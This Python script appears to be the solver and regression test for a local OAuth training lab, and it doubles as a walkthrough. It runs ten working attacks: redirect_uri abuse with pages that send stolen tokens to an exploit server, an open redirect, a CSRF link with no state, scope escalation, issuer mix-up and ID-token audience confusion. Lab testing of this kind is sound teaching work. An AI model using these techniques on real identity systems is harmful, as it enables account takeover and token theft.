#!/usr/bin/env python3
"""Solves every challenge of the OAuth lab the intended way, over HTTP only.

    python3 labs/oauth/tests/solve.py                  # all ten
    python3 labs/oauth/tests/solve.py prefix issuer    # only these

Five of the attacks need somebody else's browser: the lab's own visitors open the page the
solver stores on the exploit server. It is the lab's regression test and, read top to bottom,
a compact walkthrough. Spoilers.
"""
import json
import os
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "..", "tests"))
from labkit import Client, FLAG_RE  # noqa: E402

LAB = "oauth"
APP = os.environ.get("OAUTH_APP_URL", "http://127.0.0.1:8420")
EXPLOIT = os.environ.get("OAUTH_EXPLOIT_URL", "http://localhost:8421")
IDP = os.environ.get("OAUTH_IDP_URL", "http://127.0.0.1:8422")
URLS = [APP, EXPLOIT, IDP]

PASSWORD = "Sunday-2026x"
JSON = {"Accept": "application/json"}
server = Client(EXPLOIT)
pages = 0


def need(condition, message):
    if not condition:
        raise AssertionError(message)


def one_flag(text, what):
    found = set(FLAG_RE.findall(text))
    need(len(found) == 1, "%s: expected one flag, found %d in %r" % (what, len(found), text[-300:]))
    return found.pop()


def query(**params):
    return urllib.parse.urlencode(params, quote_via=urllib.parse.quote)


def aviary_account(email=None):
    """A browser signed in to Aviary ID with an account of ours. Signs up, or signs in if the address is taken."""
    email = email or "solver%06x@example.test" % (int(time.time() * 1000000) & 0xFFFFFF)
    browser = Client(APP)
    reply = browser.post(IDP + "/signup", {"name": "Solver", "email": email, "password": PASSWORD, "return": "/account"})
    if "already an account" in reply.text:
        reply = browser.post(IDP + "/login", {"email": email, "password": PASSWORD, "return": "/account"})
    need("Subject (sub)" in reply.text, "could not get an Aviary ID for %s" % email)
    return browser


def location(browser, url):
    """Asks for a URL with the browser's cookies and returns where it is sent, without going there."""
    class Stay(urllib.request.HTTPRedirectHandler):
        def redirect_request(self, *args, **kwargs):
            return None

    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(browser.jar), Stay())
    try:
        with opener.open(urllib.request.Request(url, headers={"User-Agent": browser.agent}), timeout=20) as reply:
            return reply.headers.get("Location") or ""
    except urllib.error.HTTPError as answer:
        return answer.headers.get("Location") or ""


def authorize_url(client, redirect, kind="code", scope="openid", **more):
    return IDP + "/authorize?" + query(response_type=kind, client_id=client, redirect_uri=redirect, scope=scope, **more)


def store(body, headers="Content-Type: text/html; charset=utf-8", path=None):
    """Stores a page on the exploit server and returns its path."""
    global pages
    if path is None:
        pages += 1
        path = "/p%d" % pages
    saved = server.post("/_/save", {"path": path, "body": body, "headers": headers}, headers=JSON).json()
    need(saved.get("ok"), "the page was not stored: %r" % saved)
    return path


def send(victim, link):
    """Stores a page that takes its visitor to the link and sends one of the lab's visitors to it."""
    server.post("/_/clear", headers=JSON)
    path = store("<!doctype html><title>Have a look at this</title><script>location = %s</script>" % json.dumps(link))
    need(server.post("/_/deliver", {"victim": victim, "path": path}, headers=JSON).json().get("ok"), "could not send %s" % victim)


def arrives(pattern, seconds=60):
    """Waits for a request on the exploit server whose address or body matches, and returns the match."""
    deadline = time.monotonic() + seconds
    while time.monotonic() < deadline:
        for hit in server.get("/_/state.json").json()["hits"]:
            found = re.search(pattern, urllib.parse.unquote(hit["uri"]) + " " + (hit.get("body") or ""))
            if found:
                return found
        time.sleep(0.7)
    raise AssertionError("nothing matching %s arrived at the exploit server" % pattern)


# What comes back after the # never reaches a server. This page sends it on as an ordinary request.
CATCH = "<!doctype html><title>One moment</title><script>if (location.hash) fetch('/caught?' + location.hash.slice(1))</script>"


# 1 ---------------------------------------------------------------------------------------
def secret():
    """The kiosk's client_secret is in its script. With it, anybody is the kiosk, with every scope the kiosk may have."""
    script = Client(APP).get("/assets/kiosk.js").text
    found = re.search(r'"id":"([^"]+)","secret":"([^"]+)"', script)
    need(found, "the kiosk's script should carry its credentials")
    web = Client(IDP)
    ask = {"grant_type": "client_credentials", "client_id": found.group(1), "client_secret": found.group(2)}
    need(web.post("/token", dict(ask, client_secret="guess", scope="records:read")).status == 401, "a wrong secret should be refused")
    need(web.post("/token", dict(ask, scope="wardens:read")).json().get("error") == "invalid_scope", "the kiosk should not get the wardens' scope")
    token = web.post("/token", dict(ask, scope="records:read")).json()["access_token"]
    return one_flag(web.get("/api/records", headers={"Authorization": "Bearer " + token}).text, "secret")


# 2 ---------------------------------------------------------------------------------------
def anywhere():
    """Lite's redirect_uri is not compared with anything: Mirela's token is sent to a page of ours."""
    store(CATCH, path="/catch")
    send("mirela", authorize_url("fieldbook-lite", EXPLOIT + "/catch", "token", "sightings:read", state="x"))
    token = arrives(r"/caught\?.*access_token=(ava_[0-9a-f]+)").group(1)
    return one_flag(Client(IDP).get("/api/sightings", headers={"Authorization": "Bearer " + token}).text, "anywhere")


# 3 ---------------------------------------------------------------------------------------
def email():
    """Pocket's server checks that the token is real and takes the email address from the request."""
    me = aviary_account()
    answer = location(me, authorize_url("fieldbook-mobile", APP + "/m", "token", "openid email profile", state="x"))
    token = re.search(r"access_token=(ava_[0-9a-f]+)", answer)
    need(token, "Aviary ID should give our own account a token: %s" % answer)
    pocket = Client(APP)
    refused = pocket.request("POST", "/m/authenticate", json_body={"email": "curator@fieldbook.test", "token": "ava_" + "0" * 40})
    need(refused.status == 401, "a made-up token should be refused")
    accepted = pocket.request("POST", "/m/authenticate", json_body={"email": "curator@fieldbook.test", "token": token.group(1)})
    need(accepted.status == 200, "our token with the curator's address should be accepted: %s" % accepted.text[:120])
    return one_flag(pocket.get("/m").text, "email")


# 4 ---------------------------------------------------------------------------------------
def prefix():
    """Notebook's redirect_uri only has to start with http://127.0.0.1:8420, and a user name may come before an @."""
    guest = Client(IDP)
    need(guest.get(authorize_url("fieldbook-web", EXPLOIT + "/in", scope="openid email")).status == 400, "another site should be refused as redirect_uri")
    mine = "http://127.0.0.1:8420@" + EXPLOIT.split("//")[1] + "/in"
    send("bram", authorize_url("fieldbook-web", mine, scope="openid email profile", state="x"))
    code = arrives(r"/in\?.*code=(avc_[0-9a-f]+)").group(1)

    # Bram's code, in a sign-in of our own: the state is ours, the code is his
    browser = Client(APP)
    started = location(browser, APP + "/web/login")
    state = re.search(r"state=([0-9a-f]+)", started).group(1)
    wrong = Client(APP).get("/web/callback", {"code": code, "state": state})
    need(wrong.status == 400, "a code should not be taken without the state of this browser")
    return one_flag(browser.get("/web/callback", {"code": code, "state": state}).text, "prefix")


# 5 ---------------------------------------------------------------------------------------
def unverified():
    """Aviary ID lets anybody claim an address, and the Club never looks at email_verified."""
    me = aviary_account("treasurer@fieldbook.test")
    need("not verified" in me.get(IDP + "/account").text, "the address should be marked as not verified")
    return one_flag(me.get(APP + "/club/login").text, "unverified")


# 6 ---------------------------------------------------------------------------------------
def scope():
    """A refreshed token may ask for a scope, and nobody compares it with the one that was agreed to."""
    me = aviary_account()
    back = location(me, authorize_url("fieldbook-sync", APP + "/sync/code", scope="openid sightings:read wardens:read"))
    code = re.search(r"code=(avc_[0-9a-f]+)", back).group(1)
    web = Client(IDP)
    tokens = web.post("/token", {"grant_type": "authorization_code", "client_id": "fieldbook-sync", "code": code, "redirect_uri": APP + "/sync/code"}).json()
    need(tokens.get("scope") == "openid sightings:read" and "refresh_token" in tokens, "Sync should get the scopes it is allowed, and a refresh token: %r" % tokens)
    refused = web.get("/api/wardens/log", headers={"Authorization": "Bearer " + tokens["access_token"]})
    need(refused.status == 403 and "insufficient_scope" in refused.text, "the first token should not open the wardens' log")
    wider = web.post("/token", {"grant_type": "refresh_token", "client_id": "fieldbook-sync", "refresh_token": tokens["refresh_token"], "scope": "wardens:read"}).json()
    need(wider.get("scope") == "wardens:read", "the refreshed token should carry the scope that was asked for: %r" % wider)
    return one_flag(web.get("/api/wardens/log", headers={"Authorization": "Bearer " + wider["access_token"]}).text, "scope")


# 7 ---------------------------------------------------------------------------------------
def state():
    """Linking sends no state: Ragnar's browser finishes a link that we started, with our Aviary ID."""
    me = aviary_account()
    need(me.get(APP + "/connect/signin").status == 403, "our Aviary ID should not be linked to anything yet")
    back = location(me, authorize_url("fieldbook-connect", APP + "/connect/callback"))
    need("/connect/callback?code=avc_" in back, "Aviary ID should send a code for linking: %s" % back)
    send("ragnar", back)
    deadline = time.monotonic() + 60
    while time.monotonic() < deadline:
        page = me.get(APP + "/connect/signin")
        if page.status == 200 and FLAG_RE.search(page.text):
            return one_flag(page.text, "state")
        time.sleep(1)
    raise AssertionError("Ragnar's account was never linked to our Aviary ID")


# 8 ---------------------------------------------------------------------------------------
def redirect():
    """Gallery's redirect_uri has to be on Fieldbook, and Fieldbook has a page that sends people anywhere."""
    guest = Client(IDP)
    need(guest.get(authorize_url("fieldbook-gallery", EXPLOIT + "/catch", "token", "albums:read")).status == 400, "another site should be refused as redirect_uri")
    need(guest.get(authorize_url("fieldbook-gallery", "http://127.0.0.1:8420@" + EXPLOIT.split("//")[1] + "/catch", "token", "albums:read")).status == 400, "the @ trick should not work here")
    need(location(Client(APP), APP + "/out?" + query(to=EXPLOIT + "/catch")) == EXPLOIT + "/catch", "/out should send people anywhere")
    store(CATCH, path="/catch")
    send("ilse", authorize_url("fieldbook-gallery", APP + "/out?" + query(to=EXPLOIT + "/catch"), "token", "albums:read", state="x"))
    token = arrives(r"/caught\?.*access_token=(ava_[0-9a-f]+)").group(1)
    return one_flag(Client(IDP).get("/api/albums", headers={"Authorization": "Bearer " + token}).text, "redirect")


# 9 ---------------------------------------------------------------------------------------
def issuer():
    """Partners asks whatever server it is pointed at. Four stored pages are an identity server that says we are the records officer."""
    as_json = "Content-Type: application/json"
    server.post("/_/clear", headers=JSON)
    store(json.dumps({"issuer": EXPLOIT, "authorization_endpoint": EXPLOIT + "/authorize", "token_endpoint": EXPLOIT + "/token", "userinfo_endpoint": EXPLOIT + "/userinfo"}),
          as_json, "/.well-known/openid-configuration")
    store("<!doctype html><script>const ask = new URLSearchParams(location.search); location = ask.get('redirect_uri') + '?code=anything&state=' + encodeURIComponent(ask.get('state'))</script>",
          path="/authorize")
    store(json.dumps({"access_token": "anything", "token_type": "Bearer"}), as_json, "/token")
    store(json.dumps({"sub": "1", "email": "records@fieldbook.test", "email_verified": True}), as_json, "/userinfo")

    browser = Client(APP)
    started = location(browser, APP + "/partners/login?" + query(issuer=EXPLOIT))
    need(started.startswith(EXPLOIT + "/authorize?"), "Partners should send the browser to our server: %s" % started)
    state_ = re.search(r"state=([0-9a-f]+)", started).group(1)
    page = browser.get("/partners/callback", {"code": "anything", "state": state_})
    need(re.search(r"client_secret=[0-9a-f]{32}", arrives(r"/token .*").group(0)), "Partners should have sent its client_secret to our token endpoint")
    return one_flag(page.text, "issuer")


# 10 --------------------------------------------------------------------------------------
def audience():
    """Anybody may register an application, signing in alone needs no consent, and the console never asks who an ID token was made for."""
    found = Client(IDP).get("/.well-known/openid-configuration").json()
    need(found.get("registration_endpoint") == IDP + "/register", "the configuration should name a registration endpoint")
    mine = Client(IDP).request("POST", "/register", json_body={"client_name": "Hide booking", "redirect_uris": [EXPLOIT + "/catch"]})
    need(mine.status == 201, "registering an application should work: %s" % mine.text[:120])
    client = mine.json()["client_id"]

    console = Client(APP)
    need(console.request("POST", "/console/authenticate", json_body={"id_token": "a.b.c"}).status == 401, "a made-up ID token should be refused")
    me = aviary_account()
    own = re.search(r"id_token=([\w.-]+)", location(me, authorize_url("fieldbook-console", APP + "/console", "id_token", nonce="n", state="x")))
    need(console.request("POST", "/console/authenticate", json_body={"id_token": own.group(1)}).status == 403, "our own Aviary ID should not be on the wardens' list")
    asked = me.get(authorize_url(client, EXPLOIT + "/catch", "id_token", "openid email", nonce="n"))
    need(asked.status == 200 and "Allow" in asked.text, "more than signing in should be put to the person")

    store(CATCH, path="/catch")
    send("sunniva", authorize_url(client, EXPLOIT + "/catch", "id_token", nonce="n", state="x"))
    id_token = arrives(r"/caught\?.*id_token=([\w.-]+)").group(1)
    accepted = console.request("POST", "/console/authenticate", json_body={"id_token": id_token})
    need(accepted.status == 200, "Sunniva's ID token, made for our application, should be accepted: %s" % accepted.text[:120])
    return one_flag(console.get("/console").text, "audience")


CHALLENGES = [
    ("secret", secret), ("anywhere", anywhere), ("email", email), ("prefix", prefix), ("unverified", unverified),
    ("scope", scope), ("state", state), ("redirect", redirect), ("issuer", issuer), ("audience", audience),
]


# What must NOT work: every app stays shut for a visitor, and the trick of one app does not open another.
def isolation():
    problems = []
    guest = Client(APP)
    for path in ("/", "/team", "/about", "/kiosk", "/lite", "/m", "/web", "/club", "/sync", "/connect", "/gallery", "/partners", "/console", "/assets/kiosk.js"):
        if FLAG_RE.search(guest.get(path).text):
            problems.append("%s shows a flag to a plain visitor" % path)
    for path in ("/", "/developers", "/account", "/.well-known/openid-configuration", "/jwks.json"):
        if FLAG_RE.search(guest.get(IDP + path).text):
            problems.append("Aviary ID shows a flag at %s" % path)
    for base, path in ((APP, "/lib/areas.php"), (APP, "/docker/seed.php"), (IDP, "/lib/idp.php"), (IDP, "/../lib/idp.php")):
        reply = guest.get(base + path)
        if reply.status == 200 and ("declare(" in reply.text or "flags" in reply.text):
            problems.append("%s%s is served" % (base, path))
    for path in ("/api/sightings", "/api/albums", "/api/records", "/api/wardens/log", "/userinfo"):
        if guest.get(IDP + path).status != 401:
            problems.append("%s answers without a token" % path)

    me = aviary_account()
    for client, kind, target in (("fieldbook-lite", "id_token", EXPLOIT + "/x"), ("fieldbook-lite", "code", EXPLOIT + "/x"), ("fieldbook-gallery", "id_token", APP + "/x")):
        answer = location(me, authorize_url(client, target, kind, "openid sightings:read albums:read"))
        if "error=" not in answer:
            problems.append("%s hands out %s: %s" % (client, kind, answer[:80]))
    for client, target in (("fieldbook-club", EXPLOIT + "/x"), ("fieldbook-console", EXPLOIT + "/x"), ("fieldbook-mobile", EXPLOIT + "/x"),
                           ("fieldbook-connect", APP + "/out?to=" + EXPLOIT), ("fieldbook-club", "http://127.0.0.1:8420@localhost:8421/x")):
        if guest.get(authorize_url(client, target)).status != 400:
            problems.append("%s accepts the redirect_uri %s" % (client, target))
    lite = re.search(r"access_token=(ava_[0-9a-f]+)", location(me, authorize_url("fieldbook-lite", APP + "/lite", "token", "sightings:read albums:read wardens:read")))
    for path in ("/api/albums", "/api/records", "/api/wardens/log", "/userinfo"):
        reply = guest.get(IDP + path, headers={"Authorization": "Bearer " + lite.group(1)})
        if reply.status == 200 and path != "/userinfo" or FLAG_RE.search(reply.text):
            problems.append("a Lite token opens %s" % path)
    if FLAG_RE.search(me.get(APP + "/club/login").text) or FLAG_RE.search(me.get(APP + "/web/login").text):
        problems.append("an Aviary ID of our own finds a flag in Club or Notebook")
    if guest.get("/connect/signin/callback", {"code": "x"}).status != 400 or guest.get("/partners/callback", {"code": "x"}).status != 400:
        problems.append("a callback takes a code without the state of the browser")
    for url in (APP + "/connect/visit?who=ragnar&pass=" + "0" * 64, IDP + "/visit?who=sunniva%40aviary.test&pass=" + "0" * 64):
        if guest.get(url).status != 404:
            problems.append("a visitors' sign-in link opens without its pass")
    return problems


def solve_all(only=None):
    """Returns (challenge, flag, seconds, error) rows, plus one row per isolation problem."""
    results = []
    for slug, solver in CHALLENGES:
        if only and slug not in only:
            continue
        started = time.monotonic()
        try:
            flag = solver()
            error = None if flag and FLAG_RE.fullmatch(flag) else "no flag came back"
        except Exception as problem:  # noqa: BLE001
            flag, error = None, "%s: %s" % (type(problem).__name__, problem)
        results.append((slug, flag, time.monotonic() - started, error))
    if not only:
        try:
            problems = isolation()
        except Exception as problem:  # noqa: BLE001
            problems = ["%s: %s" % (type(problem).__name__, problem)]
        results += [("isolation", None, 0.0, problem) for problem in problems]
    return results


if __name__ == "__main__":
    failed = 0
    for slug, flag, seconds, error in solve_all(set(sys.argv[1:])):
        if error:
            failed += 1
        print("%-4s %-14s %5.1fs  %s" % ("FAIL" if error else "ok", slug, seconds, error or flag or ""))
    sys.exit(1 if failed else 0)
